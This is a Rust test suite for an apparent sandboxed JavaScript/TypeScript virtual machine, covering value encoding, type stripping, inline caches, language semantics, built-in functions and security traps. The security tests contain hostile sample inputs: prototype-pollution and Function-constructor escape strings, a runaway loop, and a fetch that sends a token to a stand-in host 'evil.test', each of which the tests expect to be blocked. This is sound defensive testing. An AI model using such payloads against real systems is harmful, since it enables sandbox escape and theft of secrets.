//! ZeroJS/ZeroTS V2 laws: NaN-boxing, TS stripper, Hidden-Class ICs, Register VM,
//! modern JS/TS semantics, intrinsics, and capability security traps with assert_ne! knockouts.

use blindbrowser::{strip_typescript, JsPolicy, JsTrap, JsWord, NetCapability, RegVm, ShapeTable};
use std::mem::size_of;

#[test]
fn nanbox_jsword_is_64bit_safe_and_exact_across_types() {
    assert_eq!(size_of::<JsWord>(), 8);
    assert_eq!(JsWord::from_int(42).as_int(), Some(42));
    assert_eq!(JsWord::from_int(-1337).as_int(), Some(-1337));
    assert_eq!(JsWord::from_f64(3.25).as_f64(), Some(3.25));
    assert!(JsWord::from_f64(f64::NAN).as_f64().is_some_and(f64::is_nan));
    assert_eq!(JsWord::from_f64(f64::INFINITY).as_f64(), Some(f64::INFINITY));
    assert_eq!(JsWord::from_f64(f64::NEG_INFINITY).as_f64(), Some(f64::NEG_INFINITY));
    assert!(JsWord::NULL.is_nullish());
    assert!(JsWord::UNDEFINED.is_nullish());
    assert_ne!(JsWord::NULL, JsWord::UNDEFINED);
    assert_ne!(JsWord::TRUE, JsWord::FALSE);
    assert_ne!(JsWord::from_int(1), JsWord::from_bool(true));
    assert_eq!(ShapeTable::default().len(), 1);
}

#[test]
fn typescript_stripper_erases_types_and_preserves_lines_and_literals() {
    let ts = concat!(
        "export interface User<T> {\n",
        "  id: number;\n",
        "  meta: { role: string | number };\n",
        "}\n",
        "type Callback = (x: number, y?: string) => void;\n",
        "declare const AMBIENT: number;\n",
        "function pick<T>(arr: T[], idx: number): T {\n",
        "  const note: string = `user: ${idx}: ok`;\n",
        "  const flag: number = idx > 0 ? 1 : 0;\n",
        "  return (arr[idx] as T);\n",
        "}\n",
        "const nums: number[] = [10, 20, 30];\n",
        "pick<number>(nums, 2) + (\"a:b\".length as number);\n"
    );
    let js = strip_typescript(ts).expect("strip ts");
    assert_eq!(ts.lines().count(), js.lines().count(), "line numbers preserved");
    assert!(!js.contains("interface User"));
    assert!(!js.contains("type Callback"));
    assert!(!js.contains("declare const"));
    assert!(js.contains("`user: ${idx}: ok`"));
    assert!(js.contains("idx > 0 ? 1 : 0"));

    let mut vm = RegVm::new(JsPolicy::default());
    let out = vm.eval_ts(ts).expect("eval ts");
    assert_eq!(out.as_int(), Some(33));
    assert_ne!(out.as_int(), Some(0));
}

#[test]
fn typescript_stripper_preserves_js_objects_ternaries_regex_nested_tpl_and_utf8() {
    let js_obj = "const cfg = { type: 'button', public: 2200, schema: { type: 'string', example: 'SELECT 1;' } };";
    let stripped_obj = strip_typescript(js_obj).expect("strip js obj");
    assert_eq!(stripped_obj, js_obj);

    let js_tern = "const v = (ok ? (a ? 'x' : 'y') : 'z');";
    let stripped_tern = strip_typescript(js_tern).expect("strip js ternary");
    assert_eq!(stripped_tern, js_tern);

    let js_re_tpl = "const re = /^[a-z'`]+/i; const t = `outer ${`inner ${ok ? 'x' : `deep ${1 + 2}`}`}`;";
    let stripped_re_tpl = strip_typescript(js_re_tpl).expect("strip regex and nested tpl");
    assert_eq!(stripped_re_tpl, js_re_tpl);

    // 12 ASCII bytes + 2 three-byte UTF-8 chars = exact 18 bytes (never inflated to 24 bytes).
    let utf8_payload = "hello world \u{4E16}\u{754C}";
    assert_eq!(utf8_payload.len(), 18);
    let js_utf8 = format!("new TextEncoder().encode(\"{utf8_payload}\").length;");
    let stripped_utf8 = strip_typescript(&js_utf8).expect("strip utf8");
    assert_eq!(stripped_utf8, js_utf8);
    assert_eq!(stripped_utf8.len(), js_utf8.len());

    let mut vm = RegVm::new(JsPolicy::default());
    let utf8_len = vm.eval_ts(&js_utf8).expect("eval utf8 TextEncoder");
    assert_eq!(utf8_len.as_int(), Some(18));
    assert_ne!(utf8_len.as_int(), Some(24));

    let nested_eval = vm
        .eval_ts("const ok = false; const a = true; `${(ok ? (a ? 'x' : 'y') : 'z')}|${`in:${`d${1 + 2}`}`}`;")
        .expect("eval nested ternary and template");
    assert_eq!(vm.format_word(nested_eval), "z|in:d3");
    assert_ne!(vm.format_word(nested_eval), "x|in:d3");
}

#[test]
fn hidden_class_inline_cache_hits_and_blocks_prototype_pollution() {
    let ts = concat!(
        "class Point {\n",
        "  constructor(x: number, y: number) { this.x = x; this.y = y; }\n",
        "  dist2(): number { return this.x * this.x + this.y * this.y; }\n",
        "}\n",
        "let total: number = 0;\n",
        "for (let i: number = 0; i < 40; i++) {\n",
        "  const p = new Point(i, i + 1);\n",
        "  total += p.x + p.y + p.dist2();\n",
        "}\n",
        "total;\n"
    );
    let mut vm = RegVm::new(JsPolicy { max_fuel: 200_000, ..JsPolicy::default() });
    let out = vm.eval_ts(ts).expect("run class + IC");
    let (hits, misses) = vm.ic_stats();
    assert!(hits > 100, "expected >100 hidden-class IC hits, got hits={hits} misses={misses}");
    assert!(hits > misses, "IC hits must dominate misses");
    assert_ne!(out.as_int(), Some(0));
    assert_eq!(vm.eval_ts("const o = {}; o.__proto__ = 1;"), Err(JsTrap::PrototypePollutionBlocked));
    assert_eq!(vm.eval_ts("const o = {}; const k = 'constructor'; o[k]['prototype']['pwn'] = 1;"), Err(JsTrap::PrototypePollutionBlocked));
    assert_eq!(vm.eval_ts("const o = {}; const k = 'constructor'; o[k][k]('return 1')();"), Err(JsTrap::DynamicCodeForbidden));
    let jp_safe = vm.eval_ts(
        r#"
        const jp = JSON.parse('{"__proto__": 1}');
        Object.hasOwn(jp, "__proto__")
            && jp["__proto__"] === 1
            && Object.getPrototypeOf(jp) === Object.prototype;
        "#,
    );
    assert_eq!(jp_safe, Ok(JsWord::TRUE));
}

#[test]
fn modern_js_ts_semantics_closures_destructuring_try_async_and_loops() {
    let ts = concat!(
        "const makeMul = (k: number) => (v: number): number => v * k;\n",
        "const triple = makeMul(3);\n",
        "const { a, b } = { a: 4, b: 5 };\n",
        "const [x, y] = [10, 20];\n",
        "let sum = triple(a + b) + x + y;\n",
        "for (const v of [1, 2, 3]) { sum += v; }\n",
        "let sw = 0;\n",
        "switch (b) { case 5: sw = 7; break; default: sw = 99; }\n",
        "let dw = 0; do { dw += 1; } while (dw < 3);\n",
        "let caught = '';\n",
        "let fin = 0;\n",
        "try { throw 'boom'; } catch (e) { caught = `${e}!`; } finally { fin = 1; }\n",
        "const opt: any = null;\n",
        "const fallback = opt?.deep?.val ?? 11;\n",
        "async function getAsync(): Promise<number> { return await Promise.resolve(100); }\n",
        "let promOut = 0;\n",
        "Promise.resolve(5).then((n: number) => { promOut = n + 1; return promOut; });\n",
        "const aRes = await getAsync();\n",
        "`${sum}|${sw}|${dw}|${caught}|${fin}|${fallback}|${aRes}|${promOut}`;\n"
    );
    let mut vm = RegVm::new(JsPolicy { max_fuel: 200_000, ..JsPolicy::default() });
    let out = vm.eval_ts(ts).expect("modern ts");
    assert_eq!(vm.format_word(out), "63|7|3|boom!|1|11|100|6");
    assert_ne!(vm.format_word(out), "63|99|3|boom!|1|11|100|0");
}

#[test]
fn standard_intrinsics_array_string_object_map_set_u8_json_crypto_zero() {
    let ts = concat!(
        "const nums = [1, 2, 3, 4, 5];\n",
        "const evens = nums.filter(x => x % 2 === 0).map(x => x * 10);\n",
        "const sum = evens.reduce((a, b) => a + b, 0);\n",
        "const s = '  Hello ZeroTS  '.trim().toUpperCase().replace('ZEROTS', 'V2');\n",
        "const obj = Object.assign({ a: 1 }, { b: 2 });\n",
        "Object.freeze(obj); obj.a = 99;\n",
        "const m = new Map(); m.set('k', 42);\n",
        "const st = new Set([1, 2, 2, 3]); st.add(4);\n",
        "const u8 = new Uint8Array([65, 66, 67]);\n",
        "const j = JSON.parse(JSON.stringify({ ok: true, n: sum }));\n",
        "const h = crypto.sha256('abc');\n",
        "const dom = Zero.parseHtml('<div><h1>Hi</h1><iframe src=\"x\"></iframe></div>');\n",
        "`${sum}|${s}|${obj.a}|${Object.keys(obj).join(',')}|${m.get('k')}|${st.size}|${u8[1]}|${j.n}|${h.slice(0,8)}|${dom.strippedTags}`;\n"
    );
    let mut vm = RegVm::new(JsPolicy { max_fuel: 200_000, ..JsPolicy::default() });
    let out = vm.eval_ts(ts).expect("intrinsics");
    assert_eq!(
        vm.format_word(out),
        "60|HELLO V2|1|a,b|42|4|66|60|ba7816bf|1"
    );
    assert_ne!(vm.format_word(out), "60|HELLO V2|99|a,b|42|4|66|60|ba7816bf|0");
}

#[test]
fn reg_vm_security_traps_and_for_loop_range_superinstruction() {
    let mut vm = RegVm::new(JsPolicy { max_fuel: 200_000, ..JsPolicy::default() });
    let sum = vm.eval_ts("let s: number = 0; for (let i: number = 0; i < 10000; i++) { s += i; } s;").expect("loop");
    assert_eq!(sum.as_int(), Some(49_995_000));
    assert!(vm.fuel_used() < 35_000, "ForLoopRange + AddInt must run in ~2 ops/iter, used {}", vm.fuel_used());

    let mut vm_sec = RegVm::new(JsPolicy {
        max_fuel: 300,
        max_heap_objects: 6,
        net: NetCapability { allowed_hosts: vec!["ok.local".to_string()] },
        ..JsPolicy::default()
    });
    assert_eq!(vm_sec.eval_ts("eval('1+1')"), Err(JsTrap::DynamicCodeForbidden));
    assert_eq!(vm_sec.eval_ts("Function('return 1')()"), Err(JsTrap::DynamicCodeForbidden));
    assert_eq!(vm_sec.eval_ts("while (true) {}"), Err(JsTrap::FuelExhausted));

    let mut vm_heap = RegVm::new(JsPolicy { max_heap_objects: 5, ..JsPolicy::default() });
    assert!(vm_heap.eval_ts("for (let i = 0; i < 20; i++) { const o = { a: i }; }").is_ok());
    assert_eq!(vm_heap.eval_ts("const keep = []; for (let i = 0; i < 20; i++) { keep.push({ a: i }); }"), Err(JsTrap::HeapLimitExceeded));

    let mut vm_net = RegVm::new(JsPolicy {
        net: NetCapability { allowed_hosts: vec!["api.safe.test".to_string()] },
        ..JsPolicy::default()
    });
    vm_net.register_fetch_fixture("https://api.safe.test/ok", "GOOD");
    let ok = vm_net.eval_ts("blindFetch('https://api.safe.test/ok')").expect("allowed");
    assert_eq!(vm_net.format_word(ok), "GOOD");
    let bad = vm_net.eval_ts("blindFetch('https://evil.test/steal?k=tok_123')");
    assert!(matches!(bad, Err(JsTrap::EgressBlocked(_))));
}
